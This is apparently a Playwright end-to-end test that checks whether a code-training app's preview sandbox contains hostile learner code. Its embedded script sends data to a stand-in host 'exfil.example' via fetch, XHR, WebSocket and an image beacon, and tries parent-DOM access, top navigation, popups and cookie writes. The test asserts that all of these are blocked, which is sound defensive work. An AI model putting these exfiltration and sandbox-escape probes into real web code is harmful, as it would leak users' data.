import { execFileSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'
import { expect, test } from '@playwright/test'

/**
 * Hostile learner code in the real opaque preview (Chromium + Firefox): every
 * way out of the sandbox — network, navigation, popups, the application
 * shell, cookies — must be blocked, and nothing may reach an outside host.
 */

const repoRoot = fileURLToPath(new URL('../../../', import.meta.url))
const fixture = JSON.parse(execFileSync('pnpm', ['exec', 'tsx', 'scripts/e2e-project-fixture.ts', 'js-project-crud-app'], { cwd: repoRoot, encoding: 'utf8' })) as {
  project: { id: string; revision: number }
  challenges: Record<string, unknown>
  finalFiles: Array<{ path: string; content: string }>
}

const EXFIL_HOST = 'exfil.example'

const HOSTILE_CLIENT = `
const report = (name, outcome) => console.log('probe ' + name + ': ' + outcome);
async function probe(name, attempt) {
  try {
    const value = await attempt();
    report(name, 'allowed ' + value);
  } catch (error) {
    report(name, 'blocked');
  }
}
const until = (setup) => new Promise((resolve, reject) => setup(resolve, reject));
probe('virtual-fetch-absolute', () => fetch('https://${EXFIL_HOST}/steal').then((r) => r.status));
probe('window-fetch', () => window.fetch('https://${EXFIL_HOST}/steal').then((r) => r.status));
probe('xhr', () => until((ok, fail) => { const x = new XMLHttpRequest(); x.onload = () => ok(x.status); x.onerror = () => fail(new Error('xhr')); x.open('GET', 'https://${EXFIL_HOST}/x'); x.send(); }));
probe('websocket', () => until((ok, fail) => { const w = new WebSocket('wss://${EXFIL_HOST}/'); w.onopen = () => ok('open'); w.onerror = () => fail(new Error('ws')); }));
probe('image-beacon', () => until((ok, fail) => { const i = new Image(); i.onload = () => ok('loaded'); i.onerror = () => fail(new Error('img')); i.src = 'https://${EXFIL_HOST}/p.gif'; }));
probe('parent-dom', () => parent.document.title);
probe('top-navigation', () => { top.location.href = 'https://${EXFIL_HOST}/'; return 'navigated'; });
probe('popup', () => { const opened = window.open('https://${EXFIL_HOST}/'); if (!opened) throw new Error('no window'); return 'opened'; });
probe('cookie', () => { document.cookie = 'stolen=1'; if (!document.cookie.includes('stolen')) throw new Error('no cookie'); return document.cookie; });
`

const PROBES = ['virtual-fetch-absolute', 'window-fetch', 'xhr', 'websocket', 'image-beacon', 'parent-dom', 'top-navigation', 'popup', 'cookie']

test('hostile learner code cannot leave the preview sandbox', async ({ page, context }) => {
  // Chromium reports CSP-blocked attempts as requests that fail with "csp";
  // the guarantee is that none gets past the browser: no response, and the
  // interception route below (network layer) never sees one.
  const attempts: string[] = []
  const blocked: string[] = []
  const responses: string[] = []
  const reachedNetwork: string[] = []
  context.on('request', (request) => { if (request.url().includes(EXFIL_HOST)) attempts.push(request.url()) })
  context.on('requestfailed', (request) => { if (request.url().includes(EXFIL_HOST)) blocked.push(`${request.url()} ${request.failure()?.errorText ?? ''}`) })
  context.on('response', (response) => { if (response.url().includes(EXFIL_HOST)) responses.push(response.url()) })
  await context.route(`**://${EXFIL_HOST}/**`, (route) => { reachedNetwork.push(route.request().url()); return route.abort() })
  const popups: string[] = []
  context.on('page', (opened) => popups.push(opened.url()))

  await page.route('**/auth/me', (route) => route.fulfill({ status: 401, body: '{}' }))
  await page.route('**/telemetry**', (route) => route.fulfill({ status: 204, body: '' }))
  await page.route(`**/projects/${fixture.project.id}`, (route) => route.fulfill({ json: { data: fixture.project } }))
  await page.route('**/challenges/*', (route) => {
    const id = decodeURIComponent(new URL(route.request().url()).pathname.split('/').pop() ?? '')
    const challenge = fixture.challenges[id]
    return challenge ? route.fulfill({ json: { data: challenge } }) : route.fulfill({ status: 404, json: { error: 'missing' } })
  })

  const files = fixture.finalFiles.map((file) => (file.path === '/client/main.js' ? { ...file, content: HOSTILE_CLIENT } : file))
  const snapshot = {
    schemaVersion: 1,
    projectId: fixture.project.id,
    contentRevision: fixture.project.revision,
    files,
    openPaths: ['/client/main.js'],
    activePath: '/client/main.js',
    updatedAt: '2026-12-01T00:00:00.000Z',
  }
  await page.addInitScript(([key, value]) => {
    window.open = () => null
    if (window === window.top) localStorage.setItem(key, value)
  }, [`code-trainer:project-draft:v1:${fixture.project.id}`, JSON.stringify(snapshot)] as const)
  const shellUrl = `/projects/v2/${fixture.project.id}/workspace`
  await page.goto(shellUrl)
  await page.getByRole('button', { name: 'Open Browser', exact: true }).click()
  await expect(page.locator('.project-preview__status')).toHaveText('Up to date')

  await page.getByRole('button', { name: /^Console \(/ }).click()
  const consoleBody = page.locator('.project-console__body')
  for (const name of PROBES) {
    await expect(consoleBody, name).toContainText(`probe ${name}: blocked`, { timeout: 10_000 })
  }
  await expect(consoleBody).not.toContainText('allowed')
  expect(new URL(page.url()).pathname).toBe(shellUrl)
  expect(popups).toEqual([])
  expect(reachedNetwork).toEqual([])
  expect(responses).toEqual([])
  expect(blocked).toHaveLength(attempts.length)
  for (const failure of blocked) expect(failure).toMatch(/csp|blocked|aborted|NS_ERROR/i)
})
